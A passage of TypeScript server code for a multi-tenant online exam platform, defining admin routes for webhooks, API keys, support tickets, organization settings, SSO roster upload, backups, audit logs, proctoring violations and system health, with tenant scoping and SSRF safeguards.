  if (hooks.length === 0) return;
  const body = JSON.stringify({ event, at: now(), data });
  void Promise.all(hooks.map(async (w) => {
    try {
      // postWebhook checks the address once, connects to exactly that address, and never follows a redirect (a redirect could
      // point at an internal address). An unsafe URL comes back as status 0.
      w.lastStatus = await postWebhook(w.url, {
        "Content-Type": "application/json",
        "x-orcalis-event": event,
        "x-orcalis-signature": sign(decryptString(w.secret) ?? w.secret, body),
      }, body);
    } catch { w.lastStatus = 0; }
    w.lastAt = now();
  })).then(() => db.upsert("settings", s)).catch(() => { /* best-effort */ });
}

// Batch 9 of the permission migration: all 10 routes below were already
// requireRole("admin") alone with no GRADERS/STAFF mixed in, and
// system.settings is already admin-only (see Batch 1's tests) — a
// zero-ambiguity reuse, no new keys or corrections needed.
app.get("/api/admin/integrations", requirePermission("system.settings"), (req, res) => {
  const s = getOrgSettings(currentTenantId(req)!);
  res.json({
    events: WEBHOOK_EVENTS,
    webhooks: (s.webhooks ?? []).map((w) => ({ ...w, secret: decryptString(w.secret) ?? w.secret })),
    apiKeys: (s.apiKeys ?? []).map((k) => ({ id: k.id, name: k.name, prefix: k.prefix, createdAt: k.createdAt, lastUsedAt: k.lastUsedAt ?? null })),
  });
});
app.post("/api/admin/webhooks", requirePermission("system.settings"), async (req, res) => {
  const url = String(req.body?.url ?? "").trim();
  if (!(await assertSafeWebhookUrl(url))) return res.status(400).json({ error: "Enter a valid public https:// URL — private, loopback, and link-local addresses are blocked." });
  const events = Array.isArray(req.body?.events) ? (req.body.events as unknown[]).filter((e): e is WebhookEvent => WEBHOOK_EVENTS.includes(e as WebhookEvent)) : [];
  if (events.length === 0) return res.status(400).json({ error: "Pick at least one event." });
  const s = getOrgSettings(currentTenantId(req)!);
  const rawSecret = "whsec_" + randomBytes(18).toString("hex");
  const hook = { id: nanoid(10), url, events, secret: encryptString(rawSecret), active: true, createdAt: now(), lastStatus: null as number | null, lastAt: null as string | null };
  s.webhooks = [...(s.webhooks ?? []), hook];
  await db.upsert("settings", s);
  await recordAudit(req, "webhook.created", url);
  res.json({ webhook: { ...hook, secret: rawSecret } });
});
app.patch("/api/admin/webhooks/:id", requirePermission("system.settings"), async (req, res) => {
  const s = getOrgSettings(currentTenantId(req)!);
  const w = (s.webhooks ?? []).find((x) => x.id === req.params.id);
  if (!w) return res.status(404).json({ error: "Webhook not found." });
  if (typeof req.body?.active === "boolean") w.active = req.body.active;
  if (Array.isArray(req.body?.events)) w.events = (req.body.events as unknown[]).filter((e): e is WebhookEvent => WEBHOOK_EVENTS.includes(e as WebhookEvent));
  if (typeof req.body?.url === "string") {
    const newUrl = req.body.url.trim();
    if (!(await assertSafeWebhookUrl(newUrl))) return res.status(400).json({ error: "Enter a valid public https:// URL — private, loopback, and link-local addresses are blocked." });
    w.url = newUrl;
  }
  await db.upsert("settings", s);
  res.json({ webhook: { ...w, secret: decryptString(w.secret) ?? w.secret } });
});
app.delete("/api/admin/webhooks/:id", requirePermission("system.settings"), async (req, res) => {
  const s = getOrgSettings(currentTenantId(req)!);
  s.webhooks = (s.webhooks ?? []).filter((x) => x.id !== req.params.id);
  await db.upsert("settings", s);
  res.json({ ok: true });
});
app.post("/api/admin/webhooks/:id/test", requirePermission("system.settings"), (req, res) => {
  const tenantId = currentTenantId(req);
  const w = (getOrgSettings(tenantId!).webhooks ?? []).find((x) => x.id === req.params.id);
  if (!w) return res.status(404).json({ error: "Webhook not found." });
  dispatchWebhook(tenantId, (w.events[0] as WebhookEvent) || "exam.published", { test: true, message: "Test ping from Oriole." });
  res.json({ ok: true });
});

app.post("/api/admin/apikeys", requirePermission("system.settings"), async (req, res) => {
  const name = String(req.body?.name ?? "").trim() || "API key";
  const raw = "ok_live_" + randomBytes(24).toString("hex");
  const rec = { id: nanoid(10), name, prefix: raw.slice(0, 16), keyHash: createHash("sha256").update(raw).digest("hex"), createdAt: now(), lastUsedAt: null as string | null };
  const s = getOrgSettings(currentTenantId(req)!);
  s.apiKeys = [...(s.apiKeys ?? []), rec];
  await db.upsert("settings", s);
  await recordAudit(req, "apikey.created", name);
  res.json({ key: raw, record: { id: rec.id, name: rec.name, prefix: rec.prefix, createdAt: rec.createdAt } }); // raw key shown ONCE
});
app.delete("/api/admin/apikeys/:id", requirePermission("system.settings"), async (req, res) => {
  const s = getOrgSettings(currentTenantId(req)!);
  s.apiKeys = (s.apiKeys ?? []).filter((k) => k.id !== req.params.id);
  await db.upsert("settings", s);
  res.json({ ok: true });
});

// Public read-only API (v1), authenticated by a Bearer API key.
// Each key lives inside its owning tenant's OrgSettings.apiKeys, so the tenant
// isn't known from a session — it's resolved by scanning every tenant's
// settings row for a matching key hash, then stamped onto the request so each
// route below can scope its query to that one tenant only.
function requireApiKey(req: Request, res: Response, next: () => void) {
  // Plain string handling, not a regex: a backtracking pattern over a client-supplied header is a ReDoS risk.
  const header = String(req.headers.authorization ?? "");
  const apiKey = header.slice(0, 7).toLowerCase() === "bearer " ? header.slice(7).trim() : "";
  if (!apiKey) return res.status(401).json({ error: "Missing API key. Use 'Authorization: Bearer <key>'." });
  const hash = createHash("sha256").update(apiKey).digest("hex");
  let ownerTenantId: string | null = null;
  for (const s of db.data!.settings) {
    const key = (s.apiKeys ?? []).find((k) => k.keyHash === hash);
    if (key) {
      key.lastUsedAt = now();
      ownerTenantId = s.id;
      void db.upsert("settings", s);
      break;
    }
  }
  if (!ownerTenantId) return res.status(401).json({ error: "Invalid API key." });
  (req as Request & { apiKeyTenantId: string }).apiKeyTenantId = ownerTenantId;
  next();
}
app.get("/api/v1/exams", requireApiKey, (req, res) => {
  const tenantId = (req as Request & { apiKeyTenantId: string }).apiKeyTenantId;
  res.json({ exams: db.data!.exams.filter((e) => e.status === "published" && e.tenantId === tenantId).map((e) => ({ id: e.id, title: e.title, code: e.code, subject: e.subject ?? null, passingScore: e.passingScore, durationMinutes: e.durationMinutes })) });
});
app.get("/api/v1/results", requireApiKey, (req, res) => {
  const tenantId = (req as Request & { apiKeyTenantId: string }).apiKeyTenantId;
  res.json({ results: db.data!.attempts.filter((a) => a.status === "submitted" && a.tenantId === tenantId).map((a) => ({ attemptId: a.id, examId: a.examId, candidateId: a.candidateId, score: a.score, passed: a.passed, gradingStatus: a.gradingStatus ?? "auto_graded", submittedAt: a.submittedAt })) });
});
app.get("/api/v1/certificates", requireApiKey, (req, res) => {
  const tenantId = (req as Request & { apiKeyTenantId: string }).apiKeyTenantId;
  res.json({ certificates: db.data!.certificates.filter((c) => c.tenantId === tenantId).map((c) => ({ certNumber: c.certNumber, candidateId: c.candidateId, examId: c.examId, score: c.score, issuedAt: c.issuedAt })) });
});

// ---- admin: Organization / Settings ----
// First batch migrated to the fine-grained permission system (see
// server/auth.ts, shared/permissions.ts): system.settings and org.view/
// org.manage are, by default, held by exactly the same roles that
// requireRole("admin")/requireRoles(...GRADERS) already allowed here — see
// test/permissions.test.ts, which pins that mapping down. A custom role can
// now also be granted these, but no existing admin/facilitator/proctor
// account's access to these 5 routes changes.
// ---- Platform support tickets — a tenant admin reaching the platform
// operator (Super Admin), not internal school support. Single-tenant today,
// so every ticket is visible to every admin holding system.settings — same
// "one team" visibility the audit log already has, not a per-user inbox.
app.get("/api/support/tickets", requirePermission("system.settings"), (req, res) => {
  const tenantId = currentTenantId(req);
  const tickets = db.data!.supportTickets.filter((t) => t.tenantId === tenantId).sort((a, b) => b.updatedAt.localeCompare(a.updatedAt));
  res.json({ tickets });
});

app.post("/api/support/tickets", requirePermission("system.settings"), async (req, res) => {
  const actor = currentUser(req)!;
  const subject = String(req.body?.subject ?? "").trim();
  const body = String(req.body?.body ?? "").trim();
  if (!subject || subject.length > 200) return res.status(400).json({ error: "Subject is required (max 200 characters)." });
  if (!body || body.length > 5000) return res.status(400).json({ error: "Message is required (max 5000 characters)." });
  const at = new Date().toISOString();
  const ticket: SupportTicket = {
    id: nanoid(10),
    tenantId: actor.tenantId,
    subject,
    status: "open",
    createdBy: { id: actor.id, name: actor.name, email: actor.email },
    createdAt: at,
    updatedAt: at,
    messages: [{ id: nanoid(10), authorType: "tenant", authorName: actor.name, body, at }],
  };
  db.data!.supportTickets.push(ticket);
  await db.upsert("supportTickets", ticket);
  await recordAudit(req, "support.ticket_opened", subject);
  res.status(201).json({ ticket });
});

app.get("/api/support/tickets/:id", requirePermission("system.settings"), (req, res) => {
  const tenantId = currentTenantId(req);
  const ticket = db.data!.supportTickets.find((t) => t.id === req.params.id && t.tenantId === tenantId);
  if (!ticket) return res.status(404).json({ error: "Not found." });
  res.json({ ticket });
});

app.post("/api/support/tickets/:id/messages", requirePermission("system.settings"), async (req, res) => {
  const actor = currentUser(req)!;
  const ticket = db.data!.supportTickets.find((t) => t.id === req.params.id && t.tenantId === actor.tenantId);
  if (!ticket) return res.status(404).json({ error: "Not found." });
  if (ticket.status === "closed") return res.status(400).json({ error: "This ticket is closed. Reopen it by starting a new one." });
  const body = String(req.body?.body ?? "").trim();
  if (!body || body.length > 5000) return res.status(400).json({ error: "Message is required (max 5000 characters)." });
  const at = new Date().toISOString();
  ticket.messages.push({ id: nanoid(10), authorType: "tenant", authorName: actor.name, body, at });
  ticket.updatedAt = at;
  if (ticket.status === "resolved") ticket.status = "open"; // a reply to a resolved ticket reopens it
  await db.upsert("supportTickets", ticket);
  await recordAudit(req, "support.ticket_replied", ticket.subject);
  res.json({ ticket });
});

app.get("/api/admin/settings", requirePermission("system.settings"), (req, res) => res.json({ settings: getOrgSettings(currentTenantId(req)!) }));

app.patch("/api/admin/settings", requirePermission("system.settings"), async (req, res) => {
  const s = getOrgSettings(currentTenantId(req)!);
  const b = req.body ?? {};
  if (typeof b.name === "string") s.name = b.name.trim() || s.name;
  if (typeof b.supportEmail === "string") s.supportEmail = b.supportEmail.trim();
  if (typeof b.website === "string") s.website = b.website.trim();
  if (typeof b.timezone === "string") s.timezone = b.timezone.trim();
  if (typeof b.defaultPassingScore === "number") s.defaultPassingScore = Math.min(100, Math.max(0, Math.round(b.defaultPassingScore)));
  if (typeof b.defaultProctored === "boolean") s.defaultProctored = b.defaultProctored;
  if (typeof b.autoConfirmEnrollment === "boolean") s.autoConfirmEnrollment = b.autoConfirmEnrollment;
  if (typeof b.type === "string") s.type = b.type;
  if (typeof b.accreditation === "string") s.accreditation = b.accreditation.trim();
  if (typeof b.phone === "string") s.phone = b.phone.trim();
  if (typeof b.address === "string") s.address = b.address.trim();
  if (b.digestFrequency === "off" || b.digestFrequency === "daily" || b.digestFrequency === "weekly") s.digestFrequency = b.digestFrequency;
  if (typeof b.auditRetentionDays === "number") s.auditRetentionDays = Math.max(0, Math.min(3650, Math.floor(b.auditRetentionDays)));
  if (Array.isArray(b.scoreBandEdges)) {
    const edges = (b.scoreBandEdges as unknown[]).filter((v): v is number => typeof v === "number" && v > 0 && v < 100).map((v) => Math.round(v));
    const ascending = edges.every((v, i) => i === 0 || v > edges[i - 1]);
    if (edges.length >= 1 && edges.length <= 9 && ascending) s.scoreBandEdges = edges;
  }
  if (typeof b.smsReminders === "boolean") s.smsReminders = b.smsReminders;
  if (Array.isArray(b.reliabilityAlertEmails)) s.reliabilityAlertEmails = (b.reliabilityAlertEmails as unknown[]).filter((v): v is string => typeof v === "string" && v.trim().length > 0).map((v) => v.trim());
  if (Array.isArray(b.reliabilityAlertSmsNumbers)) s.reliabilityAlertSmsNumbers = (b.reliabilityAlertSmsNumbers as unknown[]).filter((v): v is string => typeof v === "string" && v.trim().length > 0).map((v) => v.trim());
  if (typeof b.reliabilityNotifyOnDegraded === "boolean") s.reliabilityNotifyOnDegraded = b.reliabilityNotifyOnDegraded;
  if (typeof b.mediaAssessmentEnabled === "boolean") s.mediaAssessmentEnabled = b.mediaAssessmentEnabled;
  if (b.learningStructure && typeof b.learningStructure === "object") {
    const ls = b.learningStructure as Record<string, unknown>;
    const current = s.learningStructure ?? DEFAULT_LEARNING_STRUCTURE;
    const mode = LEARNING_STRUCTURE_MODES.includes(ls.mode as LearningStructureMode) ? (ls.mode as LearningStructureMode) : current.mode;
    s.learningStructure = {
      mode,
      useAcademicYears: typeof ls.useAcademicYears === "boolean" ? ls.useAcademicYears : current.useAcademicYears,
      useSemesters: typeof ls.useSemesters === "boolean" ? ls.useSemesters : current.useSemesters,
      useLevels: typeof ls.useLevels === "boolean" ? ls.useLevels : current.useLevels,
      useCohorts: typeof ls.useCohorts === "boolean" ? ls.useCohorts : current.useCohorts,
      academicYearLabel: typeof ls.academicYearLabel === "string" && ls.academicYearLabel.trim() ? ls.academicYearLabel.trim() : current.academicYearLabel,
      semesterLabel: typeof ls.semesterLabel === "string" && ls.semesterLabel.trim() ? ls.semesterLabel.trim() : current.semesterLabel,
      levelLabel: typeof ls.levelLabel === "string" && ls.levelLabel.trim() ? ls.levelLabel.trim() : current.levelLabel,
      cohortLabel: typeof ls.cohortLabel === "string" && ls.cohortLabel.trim() ? ls.cohortLabel.trim() : current.cohortLabel,
    };
  }
  // null explicitly clears back to "use the platform default" — distinct
  // from the field simply being absent from this request (leave untouched).
  if (b.brandColor === null) {
    s.brandColor = null;
  } else if (typeof b.brandColor === "string") {
    const v = b.brandColor.trim();
    if (/^#[0-9a-fA-F]{6}$/.test(v)) s.brandColor = v;
  }
  // SSO auto-provisioning settings
  if (typeof b.ssoAutoProvision === "boolean") s.ssoAutoProvision = b.ssoAutoProvision;
  if (Array.isArray(b.ssoAllowedDomains)) {
    s.ssoAllowedDomains = (b.ssoAllowedDomains as unknown[])
      .filter((v): v is string => typeof v === "string" && v.trim().length > 0)
      .map((v) => v.trim().toLowerCase());
  }
  if (typeof b.ssoRosterEnabled === "boolean") s.ssoRosterEnabled = b.ssoRosterEnabled;
  await db.upsert("settings", s);
  await recordAudit(req, "settings.updated", "Updated organization settings");
  res.json({ settings: s });
});

// ── SSO Roster Management ──
// Upload a CSV of allowed students with profile data for SSO auto-provisioning.
app.get("/api/admin/sso-roster", requirePermission("system.settings"), (req, res) => {
  const s = getOrgSettings(currentTenantId(req)!);
  res.json({ roster: s.ssoRoster ?? [], enabled: s.ssoRosterEnabled ?? false });
});

app.post("/api/admin/sso-roster/upload", requirePermission("system.settings"), async (req, res) => {
  const { csv } = req.body as { csv?: string };
  if (!csv || typeof csv !== "string") return res.status(400).json({ error: "CSV data is required." });

  // Parse CSV with headers: StudentID, First Name, Middle Name, Last Name, Gender, Class, Email
  // (quoted cells may contain commas, e.g. "Mensah, Kofi", and a leading byte-order mark from Excel is ignored)
  const table = parseCsvRows(csv).map((r) => r.map((c) => c.trim()));
  if (table.length < 2) return res.status(400).json({ error: "CSV must have a header row and at least one data row." });

  const roster: SsoRosterEntry[] = [];
  const errors: string[] = [];
  const emailRe = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  const seenEmails = new Set<string>();

  // Parse header row to find column indices
  const headers = table[0].map((h) => h.toLowerCase());
  const colIndex = {
    email: headers.findIndex((h) => h === "email" || h === "mail" || h === "e-mail"),
    studentId: headers.findIndex((h) => h === "studentid" || h === "student_id" || h === "student id" || h === "id"),
    firstName: headers.findIndex((h) => h === "firstname" || h === "first_name" || h === "first name" || h === "first"),
    middleName: headers.findIndex((h) => h === "middlename" || h === "middle_name" || h === "middle name" || h === "middle" || h.startsWith("middle name")),
    lastName: headers.findIndex((h) => h === "lastname" || h === "last_name" || h === "last name" || h === "last" || h === "surname"),
    gender: headers.findIndex((h) => h === "gender" || h === "sex"),
    studentClass: headers.findIndex((h) => h === "class" || h === "studentclass" || h === "student_class" || h === "grade" || h === "level"),
  };

  if (colIndex.email === -1) {
    return res.status(400).json({ error: "CSV must have an 'Email' column." });
  }

  for (let i = 1; i < table.length; i++) {
    const cols = table[i];
    const email = (cols[colIndex.email] ?? "").toLowerCase().trim();
    if (!email) continue;

    if (!emailRe.test(email)) {
      errors.push(`Line ${i + 1}: Invalid email "${email}"`);
      continue;
    }
    if (seenEmails.has(email)) {
      errors.push(`Line ${i + 1}: Duplicate email "${email}"`);
      continue;
    }
    seenEmails.add(email);

    const entry: SsoRosterEntry = { email };
    if (colIndex.studentId !== -1 && cols[colIndex.studentId]) entry.studentId = cols[colIndex.studentId];
    if (colIndex.firstName !== -1 && cols[colIndex.firstName]) entry.firstName = cols[colIndex.firstName];
    if (colIndex.middleName !== -1 && cols[colIndex.middleName]) entry.middleName = cols[colIndex.middleName];
    if (colIndex.lastName !== -1 && cols[colIndex.lastName]) entry.lastName = cols[colIndex.lastName];
    if (colIndex.gender !== -1 && cols[colIndex.gender]) entry.gender = cols[colIndex.gender];
    if (colIndex.studentClass !== -1 && cols[colIndex.studentClass]) entry.studentClass = cols[colIndex.studentClass];
    roster.push(entry);
  }

  if (roster.length === 0) {
    return res.status(400).json({ error: "No valid entries found in CSV.", details: errors.slice(0, 10) });
  }

  const s = getOrgSettings(currentTenantId(req)!);
  s.ssoRoster = roster;
  await db.upsert("settings", s);
  await recordAudit(req, "sso.roster_uploaded", `${roster.length} students`);
  const placed = await classesFromRoster(currentTenantId(req)!, roster);
  res.json({ count: roster.length, errors: errors.slice(0, 10), classesCreated: placed?.createdClasses.length ?? 0 });
});

app.post("/api/admin/sso-roster/add", requirePermission("system.settings"), async (req, res) => {
  const body = req.body as Partial<SsoRosterEntry>;
  if (!body.email || typeof body.email !== "string") return res.status(400).json({ error: "Email is required." });
  const email = body.email.toLowerCase().trim();
  const emailRe = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  if (!emailRe.test(email)) return res.status(400).json({ error: "Invalid email format." });

  const s = getOrgSettings(currentTenantId(req)!);
  const roster = s.ssoRoster ?? [];
  if (roster.some((r) => r.email === email)) return res.status(400).json({ error: "Email already in roster." });

  const entry: SsoRosterEntry = {
    email,
    studentId: body.studentId?.trim() || undefined,
    firstName: body.firstName?.trim() || undefined,
    middleName: body.middleName?.trim() || undefined,
    lastName: body.lastName?.trim() || undefined,
    gender: body.gender?.trim() || undefined,
    studentClass: body.studentClass?.trim() || undefined,
  };
  roster.push(entry);
  s.ssoRoster = roster;
  await db.upsert("settings", s);
  await recordAudit(req, "sso.roster_added", email);
  await classesFromRoster(currentTenantId(req)!, [entry]);
  res.json({ count: roster.length });
});

app.delete("/api/admin/sso-roster/:email", requirePermission("system.settings"), async (req, res) => {
  const emailParam = Array.isArray(req.params.email) ? req.params.email[0] : req.params.email;
  const email = decodeURIComponent(emailParam).toLowerCase().trim();
  const s = getOrgSettings(currentTenantId(req)!);
  const roster = s.ssoRoster ?? [];
  const idx = roster.findIndex((r) => r.email === email);
  if (idx === -1) return res.status(404).json({ error: "Email not in roster." });
  roster.splice(idx, 1);
  s.ssoRoster = roster;
  await db.upsert("settings", s);
  await recordAudit(req, "sso.roster_removed", email);
  res.json({ count: roster.length });
});

app.delete("/api/admin/sso-roster", requirePermission("system.settings"), async (req, res) => {
  const s = getOrgSettings(currentTenantId(req)!);
  const count = s.ssoRoster?.length ?? 0;
  s.ssoRoster = [];
  await db.upsert("settings", s);
  await recordAudit(req, "sso.roster_cleared", `${count} students`);
  res.json({ cleared: count });
});

// Foundational Learning Structure config (Academic/Cohort/Hybrid) — read by
// any authenticated role, since every module eventually needs to know which
// structural concepts are active for this institution. Write access stays
// admin-only via PATCH /api/admin/settings above.
app.get("/api/learning-structure", requireAuth, (req, res) => {
  const tenantId = currentTenantId(req);
  res.json({ learningStructure: (tenantId ? getOrgSettings(tenantId).learningStructure : null) ?? DEFAULT_LEARNING_STRUCTURE });
});

// Send the admin summary digest immediately (covers the last 7 days).
// Final sweep of the permission migration: an operational trigger in the
// same admin-only bucket as backup/run-now and report scheduling.
app.post("/api/admin/digest/send-now", requirePermission("system.settings"), async (req, res) => {
  const tenantId = currentTenantId(req)!;
  const sent = await sendAdminDigest(tenantId, Date.now() - 7 * 24 * 3_600_000, "weekly");
  await recordAudit(req, "digest.sent", `${sent} admin(s)`);
  res.json({ sent });
});

// ---- admin: database backup ----
// A full gzip-compressed logical snapshot of every table, written to a folder
// outside the app's redeployable code and outside the live data directory (see
// server/backup.ts) so it survives redeploys and is picked up by whatever
// off-host/whole-account backup mechanism the host runs.
app.get("/api/admin/backup/status", requirePermission("system.settings"), (_req, res) => {
  res.json(backupStatus());
});
app.post("/api/admin/backup/run-now", requirePermission("system.settings"), async (req, res) => {
  try {
    const { file, bytes } = await runBackup();
    await recordAudit(req, "backup.run", `${path.basename(file)} (${bytes} bytes)`);
    res.json({ ok: true, file: path.basename(file), bytes });
  } catch (e) {
    res.status(500).json({ error: e instanceof Error ? e.message : "Backup failed." });
  }
});

// ---- admin: reusable rubric library (stored on org settings) ----
// Batch 11 of the permission migration: grading.view matches the existing
// GRADERS read gate; grading.manage (new) covers the two admin-only writes.
app.get("/api/admin/rubric-library", requirePermission("grading.view"), (req, res) => {
  res.json({ rubrics: getOrgSettings(currentTenantId(req)!).rubricLibrary ?? [] });
});

app.post("/api/admin/rubric-library", requirePermission("grading.manage"), async (req, res) => {
  const s = getOrgSettings(currentTenantId(req)!);
  const name = String(req.body?.name ?? "").trim();
  const criteria: RubricCriterion[] = (Array.isArray(req.body?.criteria) ? req.body.criteria : [])
    .filter((c: { label?: unknown }) => c && typeof c.label === "string" && c.label.trim())
    .map((c: { id?: unknown; label: string; maxPoints?: unknown }) => ({ id: String(c.id || nanoid(6)), label: String(c.label).trim(), maxPoints: Math.max(0, Math.round(Number(c.maxPoints) || 0)) }));
  if (!name || criteria.length === 0) return res.status(400).json({ error: "A name and at least one criterion are required." });
  const entry = { id: nanoid(8), name, criteria };
  s.rubricLibrary = [...(s.rubricLibrary ?? []), entry];
  await db.upsert("settings", s);
  await recordAudit(req, "rubric.saved", name);
  res.json({ rubric: entry });
});

app.delete("/api/admin/rubric-library/:id", requirePermission("grading.manage"), async (req, res) => {
  const s = getOrgSettings(currentTenantId(req)!);
  s.rubricLibrary = (s.rubricLibrary ?? []).filter((r) => r.id !== req.params.id);
  await db.upsert("settings", s);
  res.json({ ok: true });
});

// ---- admin: Institution structure (faculties / departments / programs / campuses / academic years) ----
const INSTITUTION_KINDS: Record<string, "faculties" | "departments" | "programs" | "campuses" | "academicYears"> = {
  faculties: "faculties", departments: "departments", programs: "programs", campuses: "campuses", "academic-years": "academicYears",
};
const byName = (a: { name: string }, b: { name: string }) => a.name.localeCompare(b.name);

app.get("/api/admin/institution", requirePermission("org.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  const own = <T extends { tenantId?: string }>(arr: T[]) => arr.filter((x) => x.tenantId === tenantId);
  const faculties = own(db.data!.faculties), departments = own(db.data!.departments), programs = own(db.data!.programs);
  const campuses = own(db.data!.campuses), academicYears = own(db.data!.academicYears);
  const tenant = tenantId ? db.data!.tenants.find((t) => t.id === tenantId) : undefined;
  const plan = tenant?.planId ? db.data!.plans.find((p) => p.id === tenant.planId) ?? null : null;
  res.json({
    settings: tenantId ? getOrgSettings(tenantId) : null,
    // Replaces the old dead OrgSettings.plan display field — this is the real,
    // Super-Admin-assigned plan and live usage against its limits, or null if
    // no plan has ever been assigned to this school.
    license: tenantId ? { planName: plan?.name ?? null, limits: plan?.limits ?? null, usage: tenantUsage(tenantId) } : null,
    counts: { faculties: faculties.length, departments: departments.length, programs: programs.length, campuses: campuses.length, academicYears: academicYears.length },
    faculties: [...faculties].sort(byName),
    departments: [...departments].sort(byName),
    programs: [...programs].sort(byName),
    campuses: [...campuses].sort(byName),
    academicYears: [...academicYears].sort((a, b) => (b.startDate ?? b.createdAt).localeCompare(a.startDate ?? a.createdAt)),
  });
});

app.post("/api/admin/institution/:kind", requirePermission("org.manage"), async (req, res) => {
  const key = INSTITUTION_KINDS[String(req.params.kind)];
  if (!key) return res.status(404).json({ error: "Unknown type." });
  const name = String(req.body?.name ?? "").trim();
  if (!name) return res.status(400).json({ error: "Name is required." });
  const tenantId = currentTenantId(req);
  const item: Record<string, unknown> = { id: nanoid(10), tenantId, name, createdAt: now() };
  const b = req.body ?? {};
  if (key === "departments") item.facultyId = b.facultyId || null;
  if (key === "programs") { item.departmentId = b.departmentId || null; if (b.level) item.level = String(b.level); }
  if (key === "campuses" && b.location) item.location = String(b.location).trim();
  const arr = (db.data as unknown as Record<string, Record<string, unknown>[]>)[key];
  const changed: Record<string, unknown>[] = []; // the other rows this one changes (a new "current" year un-marks the old one)
  if (key === "academicYears") {
    item.startDate = b.startDate || null; item.endDate = b.endDate || null; item.current = !!b.current;
    if (item.current) arr.forEach((y) => { if (y.tenantId === tenantId && y.current) { y.current = false; changed.push(y); } });
  }
  arr.push(item);
  // Save just the new row (and any year it un-marked) — not a rewrite of every table.
  await db.upsertMany(key as keyof Schema, [item, ...changed] as never);
  await recordAudit(req, `institution.${req.params.kind}.added`, name);
  res.json({ item });
});

app.delete("/api/admin/institution/:kind/:id", requirePermission("org.manage"), async (req, res) => {
  const key = INSTITUTION_KINDS[String(req.params.kind)];
  if (!key) return res.status(404).json({ error: "Unknown type." });
  const tenantId = currentTenantId(req);
  const store = db.data as unknown as Record<string, { id: string; tenantId?: string }[]>;
  const removedIds = store[key].filter((x) => x.id === req.params.id && x.tenantId === tenantId).map((x) => x.id);
  store[key] = store[key].filter((x) => !(x.id === req.params.id && x.tenantId === tenantId));
  await db.removeMany(key as keyof Schema, removedIds);
  res.json({ ok: true });
});

// ---- admin: Audit logs ----
app.get("/api/admin/audit-logs", requirePermission("system.audit_log"), async (req, res) => {
  // The tamper-evidence check (verifyChain) still walks the whole platform-wide
  // hash chain — that's an internal integrity check (true/false + which entry
  // id broke, if any), not tenant content, so it stays global. The entries
  // actually shown must not be.
  res.json({ logs: await auditStore.recentForTenant(currentTenantId(req)!, 200), integrity: await auditStore.verifyChain() });
});

// ---- admin: AI Violations (live integrity-event feed) ----
app.get("/api/admin/violations", requirePermission("monitor.view"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const userName = (id: string) => db.data!.users.find((u) => u.id === id)?.name ?? "Candidate";
  const examTitle = (id: string) => db.data!.exams.find((e) => e.id === id)?.title ?? "Examination";
  const attemptMap = new Map(db.data!.attempts.map((a) => [a.id, a]));
  // Proctor events aren't tenant-tagged themselves (not yet migrated), so scope
  // via the attempt each event belongs to instead.
  const flagged = (await proctorStore.allFlagged()).filter((e) => attemptMap.get(e.attemptId)?.tenantId === tenantId);
  const events = [...flagged]
    .sort((a, b) => b.at.localeCompare(a.at))
    .slice(0, 100)
    .map((e) => {
      const at = attemptMap.get(e.attemptId);
      return {
        id: e.id, type: e.type, severity: e.severity, message: e.message, at: e.at,
        candidate: at ? userName(at.candidateId) : "—", exam: at ? examTitle(at.examId) : "—",
        attemptId: e.attemptId,
      };
    });
  res.json({
    events,
    summary: {
      total: flagged.length,
      high: flagged.filter((e) => e.severity === "high").length,
      warning: flagged.filter((e) => e.severity === "warning").length,
      liveSessions: db.data!.attempts.filter((a) => a.status === "in_progress" && a.tenantId === tenantId).length,
    },
  });
});

// ---- admin: System health / diagnostics ----
app.get("/api/admin/system-health", requirePermission("system.settings"), async (req, res) => {
  const d = db.data!;
  const tenantId = currentTenantId(req);
  // The database itself (engine/durability/mailer/SMS/backup/env/uptime) is
  // genuinely one shared, platform-level fact — there's a single embedded
  // instance behind every tenant. The row-count breakdown is not: showing
  // the platform's total users/exams/etc. to one school's admin discloses
  // every other customer's combined scale and activity, so this counts only
  // this tenant's own rows (the handful of off-mirror stores not yet
  // tenant-tagged — proctorEvents/snapshots/answers/emails/auditLogs — are
  // omitted here rather than shown platform-wide; see the tenant-retrofit
  // follow-up on wiring tenant_id into every off-mirror store).
  res.json({
    api: "ok",
    db: {
      engine: "PostgreSQL (PGlite, embedded)",
      durable: true,
      collections: {
        users: d.users.filter((u) => u.tenantId === tenantId).length,
        exams: d.exams.filter((e) => e.tenantId === tenantId).length,
        questions: d.questions.filter((q) => q.tenantId === tenantId).length,
        registrations: d.registrations.filter((r) => r.tenantId === tenantId).length,
        attempts: d.attempts.filter((a) => a.tenantId === tenantId).length,
        certificates: d.certificates.filter((c) => c.tenantId === tenantId).length,
        announcements: d.announcements.filter((a) => a.tenantId === tenantId).length,
      },
    },
    mailer: mailerStatus(),
    sms: smsStatus(),
    backup: backupStatus(),
    env: { nodeEnv: process.env.NODE_ENV ?? "development", apiPort: PORT, webPort: 5180 },
    uptimeSeconds: Math.round(process.uptime()),
    serverTime: now(),
  });
});

// ---- admin: Status & Reliability Center ----
const RELIABILITY_DEPS = (): ReliabilityDeps => ({ dispatchWebhook, sendMail, sendSms, attemptDeadlineMs });
const SCORED_SUBSYSTEMS: ReliabilitySubsystemKey[] = RELIABILITY_SUBSYSTEMS.filter((s) => s !== "api");

app.get("/api/admin/reliability/summary", requirePermission("system.reliability_view"), async (_req, res) => {
  const nowIso = new Date().toISOString();
  const since5min = new Date(Date.now() - 5 * 60 * 1000).toISOString();
  const since24h = new Date(Date.now() - 24 * 3600 * 1000).toISOString();

  const recent = await reliabilityStore.forWindow(null, since5min, nowIso);
  const latestBySubsystem = new Map<string, (typeof recent)[number]>();
  for (const s of recent) latestBySubsystem.set(s.subsystem, s); // ascending order — last write wins = most recent

  const statuses = SCORED_SUBSYSTEMS.map((s) => latestBySubsystem.get(s)?.status ?? "operational");
  const overallStatus = statuses.includes("down") ? "down" : statuses.includes("degraded") ? "degraded" : "operational";

  const samples24h = (await reliabilityStore.forWindow(null, since24h, nowIso)).filter((s) => SCORED_SUBSYSTEMS.includes(s.subsystem));
  const uptimePct24h = samples24h.length
    ? ((samples24h.filter((s) => s.status === "operational").length + 0.5 * samples24h.filter((s) => s.status === "degraded").length) / samples24h.length) * 100
    : 100;

  const apiLatencies = (await reliabilityStore.forWindow("api", since24h, nowIso)).map((s) => s.avgLatencyMs).filter((v): v is number => v != null);
